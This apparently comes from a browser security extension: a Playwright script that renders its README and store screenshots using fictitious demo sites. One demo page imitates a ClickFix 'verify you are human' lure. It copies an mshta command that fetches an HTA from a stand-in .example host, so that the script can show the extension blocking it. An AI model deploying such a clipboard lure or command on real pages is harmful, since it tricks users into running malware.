// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 OaklandSoft. See NOTICE.md for additional terms.
// Renders the README screenshots into docs/images/ (npm run screenshots).
// With --lang=es, renders the same scenes with OakShield in Spanish into docs/store/shots/es/,
// for the Spanish store listing (npm run store-images).
// Uses the e2e harness (temporary profile, no real DNS). The demo site is served by Playwright
// under a reserved .example domain, so no real site is ever contacted or shown.
import { mkdir, writeFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { launch, waitFor, waitNotice, clickNotice, readNotice, sleep } from '../tests/e2e/harness.mjs';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const LANG = (process.argv.find((a) => a.startsWith('--lang=')) || '--lang=en').slice(7);
if (!['en', 'es'].includes(LANG)) throw new Error(`Unknown language: ${LANG}`);
const out = LANG === 'en' ? join(root, 'docs', 'images') : join(root, 'docs', 'store', 'shots', LANG);

// The explanation added to the ClickFix screenshot (not part of the page, not part of OakShield).
const CLICKFIX_NOTES = {
  en: {
    title: '⚠ Real sites never ask you to paste commands into Windows',
    tried: 'The page tried to copy:', why: '→ downloads and runs malware', instead: 'You would paste instead:',
  },
  es: {
    title: '⚠ Las webs legítimas nunca te piden pegar comandos en Windows',
    tried: 'La página intentó copiar:', why: '→ descarga y ejecuta malware', instead: 'Pegarías en su lugar:',
  },
}[LANG];
// Start of the warning OakShield puts on the clipboard (content/safety-main.js), per language.
const CLIPBOARD_WARNING = { en: /^OakShield blocked a dangerous command/, es: /^OakShield bloqueó un comando peligroso/ }[LANG];
// An ordinary local news site (fictitious): these tricks show up on all kinds of sites, often
// through a malicious ad on a legitimate page.
const SITE = 'https://maple-harbor-times.example';
const AD = 'https://win-a-prize.example/claim';
const DEMO_BLOCKED = 'https://secure-paypa1-login.example/verify-account';

const DEMO_PAGE = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Maple Harbor Times</title><style>
body{margin:0;background:#f7f5f0;color:#1f2328;font:16px/1.6 Georgia,'Times New Roman',serif}
header{background:#fff;border-bottom:3px double #1f2328;text-align:center;padding:14px 0 8px}
.logo{font:700 34px/1.1 Georgia,serif;letter-spacing:.5px}
.date{font:12px system-ui,Segoe UI,sans-serif;color:#6b7280;margin-top:4px}
nav{background:#fff;border-bottom:1px solid #d6d3cc;text-align:center;padding:8px 0;font:600 13px system-ui,Segoe UI,sans-serif}
nav a{color:#374151;margin:0 14px;text-decoration:none;text-transform:uppercase;letter-spacing:.6px}
main{max-width:760px;margin:20px auto;padding:0 24px}
.kicker{font:700 12px system-ui,Segoe UI,sans-serif;color:#b45309;text-transform:uppercase;letter-spacing:1px}
h1{font-size:30px;line-height:1.2;margin:6px 0 8px}
.by{font:13px system-ui,Segoe UI,sans-serif;color:#6b7280;margin-bottom:16px}
.photo{display:block;width:100%;aspect-ratio:16/5;border-radius:6px}
.cap{font:12px system-ui,Segoe UI,sans-serif;color:#6b7280;margin:6px 0 14px}
#more{font:600 14px system-ui,Segoe UI,sans-serif;background:#1f2328;color:#fff;border:0;border-radius:6px;padding:10px 18px;cursor:pointer}
</style></head><body>
<header><div class="logo">Maple Harbor Times</div><div class="date">Local news since 1952 · Saturday, December 12, 2026</div></header>
<nav><a href="#">Local</a><a href="#">Weather</a><a href="#">Business</a><a href="#">Sports</a><a href="#">Community</a></nav>
<main><div class="kicker">Community</div>
<h1>New riverside park opens to the public this weekend</h1>
<div class="by">By Staff Reporter · 4 min read</div>
<svg class="photo" viewBox="0 0 800 250" preserveAspectRatio="xMidYMid slice" role="img" aria-label="Park by the river">
<rect width="800" height="250" fill="#cfe8fb"/><circle cx="660" cy="60" r="30" fill="#fde68a"/>
<path d="M0 150 Q200 95 400 140 T800 125 V250 H0Z" fill="#a7d7a0"/><path d="M0 175 Q250 135 520 170 T800 160 V250 H0Z" fill="#7cc475"/>
<path d="M0 215 Q220 185 430 205 T800 195 V230 Q600 222 420 235 T0 245Z" fill="#7cb9e8"/>
<path d="M300 250 Q340 205 330 175" stroke="#e8dcc0" stroke-width="10" fill="none" stroke-linecap="round"/>
<g fill="#3f8f4a"><circle cx="120" cy="150" r="24"/><circle cx="160" cy="160" r="18"/><circle cx="560" cy="150" r="26"/><circle cx="605" cy="162" r="19"/><circle cx="720" cy="155" r="22"/></g>
<g fill="#6b4f3a"><rect x="117" y="170" width="6" height="16"/><rect x="157" y="176" width="5" height="12"/><rect x="557" y="172" width="6" height="16"/><rect x="602" y="179" width="5" height="12"/><rect x="717" y="175" width="6" height="15"/></g>
</svg>
<div class="cap">The new park adds two miles of walking trails along the river.</div>
<p>After three years of work, the riverside park opens on Saturday with walking trails, a playground and a small amphitheater for summer concerts.</p>
<button id="more">Continue reading</button></main>
<script>document.getElementById('more').addEventListener('click', () => { window.open('${AD}'); });</script></body></html>`;

// ClickFix: a small business site (fictitious) that was hacked to show a fake "verify you are
// human" check. Its steps make you paste a command into Run (Win+R). No real brand is shown, and the
// command points at a reserved .example domain.
const CLICKFIX_SITE = 'https://maple-harbor-bakery.example';
const CLICKFIX_CMD = 'mshta https://verify-check.example/human.hta # I am not a robot - Verification ID: 4821';
const CLICKFIX_PAGE = `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Maple Harbor Bakery</title><style>
body{margin:0;background:#fffaf3;color:#3b2f2a;font:16px/1.6 system-ui,Segoe UI,sans-serif}
header{display:flex;align-items:center;justify-content:space-between;padding:18px 48px;border-bottom:1px solid #eadfce}
.logo{font:700 24px Georgia,serif;color:#8a4b2a}nav a{color:#6b5a4e;margin-left:24px;text-decoration:none}
.hero{padding:70px 48px;max-width:640px}.hero h1{font:700 40px/1.15 Georgia,serif;margin:0 0 12px}
.hero p{color:#6b5a4e;font-size:18px}
.veil{position:fixed;inset:0;background:rgba(17,24,39,.55);display:flex;justify-content:center;align-items:flex-start;padding-top:40px}
.card{position:relative;width:440px;background:#fff;border-radius:10px;box-shadow:0 20px 50px rgba(0,0,0,.35);padding:24px 28px 20px}
.card h2{margin:0 0 4px;font-size:21px;color:#111827}.card .sub{color:#6b7280;font-size:14px;margin:0 0 16px}
.check{display:flex;align-items:center;gap:12px;border:1px solid #d1d5db;border-radius:6px;padding:12px 14px;background:#f9fafb;font-size:15px;color:#111827}
#robot{width:24px;height:24px;border:2px solid #9ca3af;border-radius:4px;background:#fff;cursor:pointer;padding:0}
ol{margin:16px 0 6px;padding-left:22px;color:#111827}li{margin:8px 0}
kbd{font:600 13px system-ui,Segoe UI,sans-serif;background:#f3f4f6;border:1px solid #d1d5db;border-bottom-width:2px;border-radius:5px;padding:2px 7px}
.foot{font-size:12px;color:#9ca3af;margin-top:12px}
/* Explanation added for the screenshot only (not part of the trap, not part of OakShield). */
.notes{display:none}.notes.on{display:block}
.badge{position:absolute;width:32px;height:32px;border-radius:50%;background:#ea580c;color:#fff;font:700 17px/32px system-ui,Segoe UI,sans-serif;text-align:center;box-shadow:0 3px 10px rgba(0,0,0,.35);z-index:5}
.card .badge{top:-14px;left:-14px}
.badge.notice{position:fixed;top:26px;right:362px}
.band{position:fixed;left:48px;right:48px;bottom:22px;background:#fffbeb;border:2px solid #f59e0b;border-radius:12px;padding:16px 26px 14px;box-shadow:0 12px 34px rgba(0,0,0,.35);color:#1f2937;z-index:4}
.band .badge{top:-15px;left:-15px}
.band h3{margin:0 0 10px;font:700 23px/1.3 system-ui,Segoe UI,sans-serif;color:#9a3412}
.row{display:flex;gap:12px;align-items:baseline;font:19px/1.45 system-ui,Segoe UI,sans-serif;margin:6px 0}
.mark{font-weight:700;width:20px;flex:none}.bad .mark{color:#b91c1c}.good .mark{color:#374151}
.row b{flex:none}.bad b{color:#991b1b}
.cmd{font:19px Consolas,ui-monospace,monospace;color:#b91c1c;text-decoration:line-through;text-decoration-thickness:2px}
.why{display:block;font-size:17px;color:#7f1d1d;margin-top:2px}
.quote{color:#374151}
</style></head><body>
<header><span class="logo">Maple Harbor Bakery</span><nav><a href="#">Menu</a><a href="#">Order</a><a href="#">Visit us</a></nav></header>
<div class="hero"><h1>Fresh bread every morning since 1987</h1><p>Sourdough, pastries and cakes baked daily on Harbor Street.</p></div>
<div class="veil"><div class="card">
<span class="badge notes">1</span>
<h2>Verify you are human</h2><p class="sub">Complete these steps to continue to the site.</p>
<div class="check"><button id="robot" aria-label="I'm not a robot"></button>I'm not a robot</div>
<ol><li>Press <kbd>⊞ Windows</kbd> + <kbd>R</kbd></li><li>Press <kbd>Ctrl</kbd> + <kbd>V</kbd></li><li>Press <kbd>Enter</kbd></li></ol>
<div class="foot">Verification ID: 4821</div>
</div></div>
<span class="badge notice notes">2</span>
<div class="band notes"><span class="badge">3</span>
<h3>${CLICKFIX_NOTES.title}</h3>
<div class="row bad"><span class="mark">✗</span><b>${CLICKFIX_NOTES.tried}</b><span><span class="cmd" id="cmd"></span><span class="why">${CLICKFIX_NOTES.why}</span></span></div>
<div class="row good"><span class="mark">✓</span><b>${CLICKFIX_NOTES.instead}</b><span class="quote" id="pasted"></span></div>
</div>
<script>document.getElementById('robot').addEventListener('click', () => navigator.clipboard.writeText(${JSON.stringify(CLICKFIX_CMD)}));</script>
</body></html>`;

async function hiDpi(page, width, height) {
  await page.setViewportSize({ width, height });
}

// Captures the viewport at twice the pixel density for sharper images. Uses CDP directly:
// Playwright's own screenshots keep the context's 1x density.
async function shot(page, file) {
  const { width, height } = page.viewportSize();
  const cdp = await page.context().newCDPSession(page);
  await cdp.send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false });
  await sleep(300);
  const { data } = await cdp.send('Page.captureScreenshot', { format: 'png' });
  await cdp.send('Emulation.clearDeviceMetricsOverride');
  await cdp.detach();
  await writeFile(join(out, file), Buffer.from(data, 'base64'));
}

await mkdir(out, { recursive: true });
const h = await launch({ lang: LANG === 'en' ? 'en-US' : LANG });
try {
  await h.context.route(`${SITE}/**`, (route) => route.fulfill({ contentType: 'text/html', body: DEMO_PAGE }));
  const ext = (path) => new URL(path, h.sw.url()).href;

  // 1. On-page notice after a real click on "Continue reading": a malicious ad tries to open a window.
  const site = await h.context.newPage();
  await hiDpi(site, 1280, 720);
  await site.goto(`${SITE}/community/riverside-park-opens`);
  await site.waitForLoadState('load');
  await sleep(300);
  await site.locator('#more').scrollIntoViewIfNeeded();
  const box = await site.locator('#more').boundingBox();
  await site.mouse.click(box.x + box.width / 2, box.y + box.height / 2);
  await waitNotice(site);
  await sleep(700); // let the notice finish its entrance
  await shot(site, 'notice.png');
  for (const p of h.context.pages()) if (p !== site && p.url().startsWith(AD)) await p.close();

  // 2. Toolbar popup for that site (the popup acts on the active tab).
  const popup = await h.context.newPage();
  await hiDpi(popup, 380, 640);
  await popup.goto(ext('/popup/popup.html'));
  await site.bringToFront();
  await popup.reload();
  await popup.locator('#main').waitFor({ state: 'visible', timeout: 5000 });
  await sleep(300);
  // Crop to the popup's own size, as the browser shows it.
  const size = await popup.evaluate(() => {
    const r = document.body.getBoundingClientRect();
    const m = parseFloat(getComputedStyle(document.body).marginRight) || 0;
    return { w: Math.ceil(r.right + m), h: Math.ceil(r.bottom + (parseFloat(getComputedStyle(document.body).marginBottom) || 0)) };
  });
  await hiDpi(popup, size.w, size.h);
  await shot(popup, 'popup.png');
  await popup.close();

  // 3. Warning page of the malware & phishing list, with a demonstration address.
  const blocked = await h.context.newPage();
  await hiDpi(blocked, 1100, 760);
  await blocked.goto(ext('/blocked/blocked.html?list=malware'));
  await blocked.locator('#box').waitFor({ state: 'visible', timeout: 5000 });
  await blocked.evaluate((url) => {
    const host = new URL(url).host;
    document.getElementById('lead').textContent = chrome.i18n.getMessage('blockedLead', [host]);
    document.getElementById('url').textContent = url;
    document.getElementById('url').hidden = false;
    document.getElementById('continue').hidden = false;
    document.activeElement?.blur();
  }, DEMO_BLOCKED);
  await sleep(300);
  await shot(blocked, 'blocked.png');
  await blocked.close();

  // 4. Settings page, Protection section (block lists, anti-malware, anti-phishing...).
  const options = await h.context.newPage();
  await hiDpi(options, 1100, 820);
  // A recent successful update check, as a normal installation shows it.
  await h.storage(() => chrome.storage.local.set({ listUpdate: { lists: {}, lastCheck: Date.now() - 42 * 60000, lastSuccess: Date.now() - 42 * 60000, lastError: '' } }));
  // The page shows one section at a time: open Protection directly.
  await options.goto(ext('/options/options.html#protection'));
  await options.waitForLoadState('load');
  await waitFor(async () => (await options.locator('#protection-body').isVisible()) &&
    (await options.locator('#protection-body').innerText()).length > 100);
  await options.evaluate(() => window.scrollTo(0, 0));
  await sleep(500);
  await shot(options, 'options.png');
  await options.close();

  // 5. ClickFix: ticking the fake check makes the page copy a command; OakShield copies a warning
  // instead and says so. The explanation band is filled in from the real clipboard.
  await h.context.route(`${CLICKFIX_SITE}/**`, (route) => route.fulfill({ contentType: 'text/html', body: CLICKFIX_PAGE }));
  await h.context.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: CLICKFIX_SITE });
  const fix = await h.context.newPage();
  await hiDpi(fix, 1280, 720);
  await fix.goto(`${CLICKFIX_SITE}/`);
  await fix.waitForLoadState('load');
  // OakShield first warns about the "press Win+R" steps (a full-page warning): close it, as someone who
  // carries on would, so the scene shows what happens next.
  const lure = await waitNotice(fix);
  await sleep(700); // past the warning's input delay
  await clickNotice(fix, lure, 'dismiss');
  await waitFor(async () => {
    const left = await readNotice(fix);
    await left?.cdp.detach().catch(() => {});
    return left === null;
  });
  await sleep(300);
  const robot = await fix.locator('#robot').boundingBox();
  await fix.mouse.click(robot.x + robot.width / 2, robot.y + robot.height / 2);
  const n = await waitNotice(fix);
  await n.cdp.detach();
  const copied = await fix.evaluate(() => navigator.clipboard.readText());
  if (!CLIPBOARD_WARNING.test(copied)) throw new Error('ClickFix was not blocked: ' + copied);
  // Explain the scene: numbered markers and a band with the command the page tried to copy and the
  // first sentence of what is really on the clipboard now (OakShield's warning).
  await fix.evaluate(({ cmd, pasted }) => {
    document.getElementById('cmd').textContent = cmd;
    document.getElementById('pasted').textContent = pasted;
    for (const el of document.querySelectorAll('.notes')) el.classList.add('on');
  }, { cmd: CLICKFIX_CMD.split(' #')[0], pasted: `"${copied.split('. ')[0]}. …"` });
  await fix.evaluate(() => document.activeElement?.blur());
  await sleep(700);
  await shot(fix, 'clickfix.png');
  await fix.close();

  console.log(`Screenshots written to ${out.slice(root.length + 1).split('\\').join('/')}`);
} finally {
  await h.close();
}
